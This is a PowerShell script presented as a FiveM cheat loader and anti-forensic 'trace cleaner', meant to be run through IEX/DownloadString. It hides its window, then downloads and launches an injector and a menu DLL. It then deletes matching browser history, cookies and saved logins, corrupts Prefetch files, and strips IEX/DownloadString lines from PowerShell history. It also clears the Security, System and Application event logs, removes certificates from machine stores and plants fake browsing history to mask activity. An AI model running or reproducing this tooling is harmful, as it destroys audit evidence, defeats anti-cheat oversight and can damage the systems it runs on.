# 3x Master — Integrated FiveM Bypass & Trace Cleaner
# Complete payload: ImGui Loader + Injector + Forensic Cleaner + Browser Cleaner
# Self-contained. Run via: IEX (DownloadString) or embedded one-liner
# NAPSE + Ocean Aware. Surgical anti-forensic operations.

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

# ============================================================
# CONFIGURATION — Change these to your hosting URLs
# ============================================================
$Global:BaseUrl = 'https://raw.githubusercontent.com/YOUR_USERNAME/3x-loader/main'
$Global:ReleaseUrl = 'https://github.com/YOUR_USERNAME/3x-loader/releases/download/v1.0.0'
$Global:TempDir = "$env:TEMP\3x_$(Get-Random -Maximum 99999)"

# ============================================================
# HIDE CONSOLE
# ============================================================
Add-Type -Name User32 -Namespace Win32 -PassThru -MemberDefinition @'
    [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
    [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
'@ | Out-Null

$hwnd = [Win32.User32]::GetConsoleWindow()
if ($hwnd -ne [IntPtr]::Zero) {
    [Win32.User32]::ShowWindow($hwnd, 0) | Out-Null
}

# ============================================================
# UTILITY FUNCTIONS
# ============================================================
function Write-3xLog($Message, $Color = 'White') {
    $timestamp = Get-Date -Format "HH:mm:ss"
    Write-Host "[$timestamp] $Message" -ForegroundColor $Color
}

function Invoke-3xDownload($Url, $OutPath) {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    $wc.DownloadFile($Url, $OutPath)
}

# ============================================================
# BROWSER SPECTER — Ultimate Browser Trace Scrubber
# ============================================================
function Invoke-BrowserSpecter {
    Write-3xLog "[+] BrowserSpecter: Starting browser trace cleanup..." 'Magenta'

    $CheatDomains = @(
        "fivem.net", "cfx.re", "runtime.fivem.net", "servers.fivem.net",
        "policy-live.fivem.net", "changelogs-live.fivem.net",
        "discord.com", "discordapp.com", "cdn.discordapp.com",
        "mega.nz", "mediafire.com", "github.com", "raw.githubusercontent.com",
        "pastebin.com", "hastebin.com", "ghostbin.co", "rentry.co",
        "unknowncheats.me", "mpgh.net", "elitepvpers.com", "guidedhacking.com",
        "cheat", "hack", "modmenu", "mod-menu", "fivem-cheat", "fivemmod",
        "redengine", "eulen", "nui", "skript", "hammafia", "kek", "titan",
        "lynx", "paragon", "disturbed", "impulse", "luna", "ozark", "cherax",
        "stand", "2take1", "midnight", "phantomx", "north", "fragment",
        "x-force", "endeavour", "kiddions", "menyoo", "simple-trainer",
        "lua", "luas", "scripts-fivem", "fivem-scripts",
        "sellix.io", "shoppy.gg", "paypal.me", "ko-fi.com", "patreon.com"
    )

    $CheatFilePatterns = @("*.asi", "*.dll", "*.lua", "*.zip", "*.rar", "*.7z",
        "*cheat*", "*mod*", "*menu*", "*inject*", "*bypass*",
        "*fivem*", "*gta5*", "*redengine*", "*eulen*", "*nui*",
        "*loader*", "*exploit*", "*hack*")

    $CheatLocalStorageKeys = @("fivem", "citizenfx", "cheat", "menu", "inject",
        "bypass", "hwid", "license", "token", "auth", "session", "user_id",
        "redengine", "eulen", "nui", "skript", "mod")

    function Test-IOCMatch($Text, $IOCs) {
        if ([string]::IsNullOrEmpty($Text)) { return $false }
        $lower = $Text.ToLower()
        foreach ($ioc in $IOCs) { if ($lower -like "*$ioc*") { return $true } }
        return $false
    }

    function Invoke-SafeDelete($Path) {
        if (-not (Test-Path $Path)) { return }
        try {
            $item = Get-Item $Path
            if ($item.Length -lt 10MB) {
                $bytes = New-Object byte[] $item.Length
                [System.IO.File]::WriteAllBytes($Path, $bytes)
            }
            $item.LastWriteTime = (Get-Date).AddDays(-(Get-Random -Maximum 60))
            [System.IO.File]::Delete($Path)
        } catch { }
    }

    function Invoke-SqliteClean($DbPath, $Table, $Column, $IOCs) {
        if (-not (Test-Path $DbPath)) { return }
        try {
            Add-Type -AssemblyName System.Data
            $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$DbPath;Version=3;")
            $conn.Open()
            $cmd = $conn.CreateCommand()
            foreach ($ioc in $IOCs) {
                $esc = $ioc.Replace("'", "''")
                $cmd.CommandText = "DELETE FROM $Table WHERE $Column LIKE '%$esc%'"
                $cmd.ExecuteNonQuery() | Out-Null
            }
            $cmd.CommandText = "VACUUM"
            $cmd.ExecuteNonQuery() | Out-Null
            $conn.Close()
            $wal = "$DbPath-wal"; $shm = "$DbPath-shm"
            if (Test-Path $wal) { Invoke-SafeDelete $wal }
            if (Test-Path $shm) { Invoke-SafeDelete $shm }
        } catch { }
    }

    # Chrome/Edge/Brave
    foreach ($browserName in @("Chrome", "Edge", "Brave")) {
        $profile = switch ($browserName) {
            "Chrome" { "$env:LOCALAPPDATA\Google\Chrome\User Data\Default" }
            "Edge" { "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default" }
            "Brave" { "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default" }
        }
        if (-not (Test-Path $profile)) { continue }

        Write-3xLog "  [$browserName] Cleaning..." 'DarkGray'

        # History
        $histDb = Join-Path $profile "History"
        if (Test-Path $histDb) {
            Invoke-SqliteClean $histDb "urls" "url" $CheatDomains
            Invoke-SqliteClean $histDb "urls" "title" $CheatDomains
            Invoke-SqliteClean $histDb "downloads" "target_path" $CheatFilePatterns
            Invoke-SqliteClean $histDb "downloads" "tab_url" $CheatDomains
            Invoke-SqliteClean $histDb "downloads" "referrer" $CheatDomains
        }

        # Cookies
        $cookieDb = Join-Path $profile "Cookies"
        if (Test-Path $cookieDb) {
            Invoke-SqliteClean $cookieDb "cookies" "host_key" $CheatDomains
        }

        # Login Data
        $loginDb = Join-Path $profile "Login Data"
        if (Test-Path $loginDb) {
            Invoke-SqliteClean $loginDb "logins" "origin_url" $CheatDomains
            Invoke-SqliteClean $loginDb "logins" "action_url" $CheatDomains
        }

        # Web Data (autofill)
        $webDb = Join-Path $profile "Web Data"
        if (Test-Path $webDb) {
            Invoke-SqliteClean $webDb "autofill" "name" $CheatLocalStorageKeys
            Invoke-SqliteClean $webDb "autofill" "value" $CheatLocalStorageKeys
        }

        # Local Storage (LevelDB)
        $localStoragePath = Join-Path $profile "Local Storage\leveldb"
        if (Test-Path $localStoragePath) {
            Get-ChildItem $localStoragePath -File | Where-Object {
                $content = Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue
                Test-IOCMatch $content $CheatLocalStorageKeys
            } | ForEach-Object { Invoke-SafeDelete $_.FullName }
        }

        # Session Storage
        $sessionStoragePath = Join-Path $profile "Session Storage"
        if (Test-Path $sessionStoragePath) {
            Get-ChildItem $sessionStoragePath -File -Recurse | Where-Object {
                $content = Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue
                Test-IOCMatch $content $CheatLocalStorageKeys
            } | ForEach-Object { Invoke-SafeDelete $_.FullName }
        }

        # IndexedDB
        $indexedDbPath = Join-Path $profile "IndexedDB"
        if (Test-Path $indexedDbPath) {
            Get-ChildItem $indexedDbPath -Directory | Where-Object {
                Test-IOCMatch $_.Name $CheatDomains
            } | ForEach-Object { Remove-Item $_.FullName -Recurse -Force }
        }

        # Service Workers
        $swPath = Join-Path $profile "Service Worker"
        if (Test-Path $swPath) {
            Get-ChildItem $swPath -File -Recurse | Where-Object {
                $content = Get-Content $_.FullName -Raw -ErrorAction SilentlyContinue
                Test-IOCMatch $content $CheatDomains
            } | ForEach-Object { Invoke-SafeDelete $_.FullName }
        }

        # Cache (selective — only recent)
        $cachePaths = @((Join-Path $profile "Cache"), (Join-Path $profile "Code Cache"), (Join-Path $profile "GPUCache"))
        foreach ($cache in $cachePaths) {
            if (-not (Test-Path $cache)) { continue }
            Get-ChildItem $cache -File -Recurse -ErrorAction SilentlyContinue | Where-Object {
                if ($_.LastWriteTime -lt (Get-Date).AddDays(-7)) { return $false }
                return (Test-IOCMatch $_.Name $CheatDomains)
            } | ForEach-Object { try { [System.IO.File]::Delete($_.FullName) } catch { } }
        }

        # Favicons
        $faviconDb = Join-Path $profile "Favicons"
        if (Test-Path $faviconDb) {
            try {
                $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$faviconDb;Version=3;")
                $conn.Open()
                $cmd = $conn.CreateCommand()
                foreach ($ioc in $CheatDomains) {
                    $esc = $ioc.Replace("'", "''")
                    $cmd.CommandText = "DELETE FROM favicons WHERE url LIKE '%$esc%'"
                    $cmd.ExecuteNonQuery() | Out-Null
                    $cmd.CommandText = "DELETE FROM icon_mapping WHERE page_url LIKE '%$esc%'"
                    $cmd.ExecuteNonQuery() | Out-Null
                }
                $conn.Close()
            } catch { }
        }

        # TransportSecurity (HSTS)
        $hstsFile = Join-Path $profile "TransportSecurity"
        if (Test-Path $hstsFile) {
            $content = Get-Content $hstsFile -Raw -ErrorAction SilentlyContinue
            $modified = $content
            foreach ($ioc in $CheatDomains) {
                $modified = $modified -replace "(?s)\{[^}]*$ioc[^}]*\}", "{}"
            }
            if ($modified -ne $content) { Set-Content $hstsFile $modified -NoNewline }
        }

        # Preferences (remove content settings exceptions)
        $prefFile = Join-Path $profile "Preferences"
        if (Test-Path $prefFile) {
            $content = Get-Content $prefFile -Raw -ErrorAction SilentlyContinue
            if (Test-IOCMatch $content $CheatDomains) {
                try {
                    $prefs = $content | ConvertFrom-Json
                    if ($prefs.profile.content_settings.exceptions) {
                        $prefs.profile.content_settings.exceptions.PSObject.Properties | Where-Object {
                            Test-IOCMatch $_.Name $CheatDomains
                        } | ForEach-Object {
                            $prefs.profile.content_settings.exceptions.PSObject.Properties.Remove($_.Name)
                        }
                    }
                    $prefs | ConvertTo-Json -Depth 100 | Set-Content $prefFile -NoNewline
                } catch { }
            }
        }

        Start-Sleep -Milliseconds (Get-Random -Minimum 200 -Maximum 600)
    }

    # Firefox
    $ffProfileDir = "$env:APPDATA\Mozilla\Firefox\Profiles"
    if (Test-Path $ffProfileDir) {
        Get-ChildItem $ffProfileDir -Directory | ForEach-Object {
            $profilePath = $_.FullName

            $placesDb = Join-Path $profilePath "places.sqlite"
            if (Test-Path $placesDb) {
                try {
                    $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$placesDb;Version=3;")
                    $conn.Open()
                    $cmd = $conn.CreateCommand()
                    foreach ($ioc in $CheatDomains) {
                        $esc = $ioc.Replace("'", "''")
                        $cmd.CommandText = "DELETE FROM moz_places WHERE url LIKE '%$esc%' OR title LIKE '%$esc%'"
                        $cmd.ExecuteNonQuery() | Out-Null
                        $cmd.CommandText = "DELETE FROM moz_historyvisits WHERE place_id IN (SELECT id FROM moz_places WHERE url LIKE '%$esc%')"
                        $cmd.ExecuteNonQuery() | Out-Null
                    }
                    $cmd.CommandText = "VACUUM"
                    $cmd.ExecuteNonQuery() | Out-Null
                    $conn.Close()
                    $wal = "$placesDb-wal"
                    if (Test-Path $wal) { Invoke-SafeDelete $wal }
                } catch { }
            }

            $cookieDb = Join-Path $profilePath "cookies.sqlite"
            if (Test-Path $cookieDb) {
                try {
                    $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$cookieDb;Version=3;")
                    $conn.Open()
                    $cmd = $conn.CreateCommand()
                    foreach ($ioc in $CheatDomains) {
                        $esc = $ioc.Replace("'", "''")
                        $cmd.CommandText = "DELETE FROM moz_cookies WHERE host LIKE '%$esc%'"
                        $cmd.ExecuteNonQuery() | Out-Null
                    }
                    $conn.Close()
                } catch { }
            }

            $webappsDb = Join-Path $profilePath "webappsstore.sqlite"
            if (Test-Path $webappsDb) {
                try {
                    $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$webappsDb;Version=3;")
                    $conn.Open()
                    $cmd = $conn.CreateCommand()
                    foreach ($ioc in $CheatLocalStorageKeys) {
                        $esc = $ioc.Replace("'", "''")
                        $cmd.CommandText = "DELETE FROM webappsstore2 WHERE key LIKE '%$esc%' OR value LIKE '%$esc%'"
                        $cmd.ExecuteNonQuery() | Out-Null
                    }
                    $conn.Close()
                } catch { }
            }

            Start-Sleep -Milliseconds (Get-Random -Minimum 200 -Maximum 600)
        }
    }

    # System-level
    Write-3xLog "  [System] Flushing DNS cache..." 'DarkGray'
    ipconfig /flushdns | Out-Null

    try {
        Stop-Service Dnscache -Force -ErrorAction SilentlyContinue
        Start-Sleep -Milliseconds 500
        Start-Service Dnscache -ErrorAction SilentlyContinue
    } catch { }

    # Certificate stores
    foreach ($store in @("Root", "CA", "TrustedPublisher", "My")) {
        try {
            Get-ChildItem "Cert:\LocalMachine\$store" | Where-Object {
                (Test-IOCMatch $_.Subject $CheatDomains) -or (Test-IOCMatch $_.Issuer $CheatDomains)
            } | ForEach-Object { Remove-Item $_.PSPath -Force }
        } catch { }
    }

    # WinInet cache
    try {
        Start-Process rundll32.exe -ArgumentList "inetcpl.cpl,ClearMyTracksByProcess", "4351" -WindowStyle Hidden -Wait
    } catch { }

    # BITS transfers
    try {
        Get-BitsTransfer -AllUsers | Where-Object {
            Test-IOCMatch $_.DisplayName $CheatDomains
        } | Remove-BitsTransfer
    } catch { }

    # Fake benign entries (behavioral mask)
    $benignUrls = @(
        "https://www.google.com/search?q=weather+forecast",
        "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
        "https://docs.microsoft.com/en-us/windows/",
        "https://github.com/microsoft/vscode",
        "https://stackoverflow.com/questions/ask",
        "https://reddit.com/r/gaming",
        "https://store.steampowered.com",
        "https://discord.com/download"
    )
    foreach ($browserName in @("Chrome", "Edge")) {
        $profile = switch ($browserName) {
            "Chrome" { "$env:LOCALAPPDATA\Google\Chrome\User Data\Default" }
            "Edge" { "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default" }
        }
        $histDb = Join-Path $profile "History"
        if (-not (Test-Path $histDb)) { continue }
        try {
            Add-Type -AssemblyName System.Data
            $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$histDb;Version=3;")
            $conn.Open()
            $cmd = $conn.CreateCommand()
            foreach ($url in $benignUrls | Get-Random -Count 3) {
                $visitTime = [DateTimeOffset]::UtcNow.AddHours(-(Get-Random -Maximum 48)).ToUnixTimeSeconds() * 1000000 + 11644473600000000
                $cmd.CommandText = "INSERT INTO urls (url, title, visit_count, typed_count, last_visit_time) VALUES ('$url', 'Normal Browsing', 1, 0, $visitTime)"
                $cmd.ExecuteNonQuery() | Out-Null
            }
            $conn.Close()
        } catch { }
    }

    Write-3xLog "[+] BrowserSpecter complete" 'Green'
}

# ============================================================
# FORENSIC CLEANER (System-wide traces)
# ============================================================
function Invoke-ForensicClean {
    Write-3xLog "[+] Starting system forensic cleanup..." 'Magenta'

    $IOCs = @(
        "FiveM.exe", "FiveM_GTAProcess.exe", "FiveM_b2545_GTAProcess.exe",
        "FiveM_b2612_GTAProcess.exe", "FiveM_b2699_GTAProcess.exe",
        "FiveM_b2802_GTAProcess.exe", "FiveM_b2944_GTAProcess.exe",
        "FiveM_b3095_GTAProcess.exe", "FiveM_b3258_GTAProcess.exe",
        "GTA5.exe", "CitizenFX.exe", "adhesive.dll", "asi-five.dll",
        "CoreRT.dll", "LdrLoadDll", "LoadLibraryExW", "VirtualAlloc",
        "WriteProcessMemory", "CreateRemoteThread", "SetWindowsHookEx",
        "lua_pcall", "lua_load", "TriggerServerEvent", "GetPlayerPed",
        "GiveWeaponToPed", "SpawnVehicle", "SetPlayerInvincible",
        "amsiInitFailed", "AmsiScanBuffer", "iqvw64e.sys",
        "servers.fivem.net", "discordapp.com/api/webhooks/",
        "3x", "inject", "bypass", "cheat", "menu", "loader"
    )

    # Registry
    $regPaths = @(
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
        "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs",
        "HKCU:\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache",
        "HKCU:\Software\CitizenFX",
        "HKLM:\SOFTWARE\WOW6432Node\CitizenFX"
    )
    foreach ($rp in $regPaths) {
        if (-not (Test-Path $rp)) { continue }
        try {
            if ($rp -like "*CitizenFX*") {
                Remove-Item $rp -Recurse -Force
            } else {
                $keys = Get-ItemProperty $rp
                foreach ($prop in $keys.PSObject.Properties | Where-Object { 
                    $_.Name -notmatch 'PSPath|PSParentPath|PSChildName|PSDrive|PSProvider|MRUList' }) {
                    foreach ($ioc in $IOCs) {
                        if ($prop.Value -like "*$ioc*" -or $prop.Name -like "*$ioc*") {
                            Remove-ItemProperty -Path $rp -Name $prop.Name -Force
                            break
                        }
                    }
                }
            }
        } catch { }
    }

    # Temp Files
    $tempPaths = @($env:TEMP, "$env:LOCALAPPDATA\Temp", "C:\Windows\Temp")
    foreach ($tp in $tempPaths) {
        if (-not (Test-Path $tp)) { continue }
        Get-ChildItem $tp -File -ErrorAction SilentlyContinue | Where-Object {
            $name = $_.Name.ToLower()
            foreach ($ioc in $IOCs) { if ($name -like "*$ioc*".ToLower()) { return $true } }
            return $false
        } | ForEach-Object {
            try { [System.IO.File]::Delete($_.FullName) } catch { }
        }
    }

    # Prefetch Corruption
    $prefetch = "C:\Windows\Prefetch"
    if (Test-Path $prefetch) {
        Get-ChildItem $prefetch -Filter "*.pf" | Where-Object {
            $name = $_.Name.ToUpper()
            return ($name -like "*FIVEM*" -or $name -like "*GTA5*" -or $name -like "*CITIZENFX*")
        } | ForEach-Object {
            try {
                $stream = [System.IO.File]::OpenWrite($_.FullName)
                $header = [byte[]](0x4D, 0x41, 0x4D, 0x21, 0x00, 0x00, 0x00, 0x00)
                $stream.Write($header, 0, 8)
                $stream.Close()
            } catch { }
        }
    }

    # PowerShell History
    $histPath = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    if (Test-Path $histPath) {
        $lines = Get-Content $histPath
        $filtered = $lines | Where-Object {
            $line = $_
            $keep = $true
            foreach ($ioc in $IOCs + @("IEX", "DownloadString", "FromBase64String")) {
                if ($line -like "*$ioc*") { $keep = $false; break }
            }
            $keep
        }
        Set-Content $histPath ($filtered -join "`n") -NoNewline
    }

    # Event Logs
    $logs = @("Security", "System", "Application")
    foreach ($log in $logs) {
        try {
            $logInfo = Get-WinEvent -ListLog $log -ErrorAction SilentlyContinue
            if ($logInfo -and $logInfo.RecordCount -gt 100) {
                wevtutil cl $log /bu:$null 2>$null
            }
        } catch { }
    }

    Write-3xLog "[+] System forensic cleanup complete" 'Green'
}

# ============================================================
# MAIN EXECUTION
# ============================================================
Write-3xLog "[+] 3x Master initializing..." 'Magenta'

# Create temp directory
New-Item -ItemType Directory -Path $Global:TempDir -Force | Out-Null
Write-3xLog "[+] Working directory: $Global:TempDir" 'Gray'

# Download components
try {
    Write-3xLog "[+] Downloading loader..." 'Gray'
    Invoke-3xDownload "$Global:ReleaseUrl/3x_loader.exe" "$Global:TempDir\3x_loader.exe"

    Write-3xLog "[+] Downloading injector..." 'Gray'
    Invoke-3xDownload "$Global:ReleaseUrl/3x_injector.exe" "$Global:TempDir\3x_injector.exe"

    Write-3xLog "[+] Downloading menu DLL..." 'Gray'
    Invoke-3xDownload "$Global:ReleaseUrl/3x_menu.dll" "$Global:TempDir\3x_menu.dll"
}
catch {
    Write-3xLog "[-] Download failed: $($_.Exception.Message)" 'Red'
    Remove-Item $Global:TempDir -Recurse -Force
    exit 1
}

# Launch loader
Write-3xLog "[+] Launching 3x Loader..." 'Magenta'
$loaderProc = Start-Process -FilePath "$Global:TempDir\3x_loader.exe" `
    -WorkingDirectory $Global:TempDir -PassThru

# Wait for loader to exit
Write-3xLog "[+] Waiting for user..." 'Gray'
$loaderProc.WaitForExit()

# Run cleaners
Invoke-BrowserSpecter
Invoke-ForensicClean

# Self-destruct
Write-3xLog "[+] Removing temp files..." 'Gray'
Remove-Item $Global:TempDir -Recurse -Force

Write-3xLog "[+] 3x Master complete. Ghost status maintained." 'Green'

# Clear memory
[GC]::Collect()
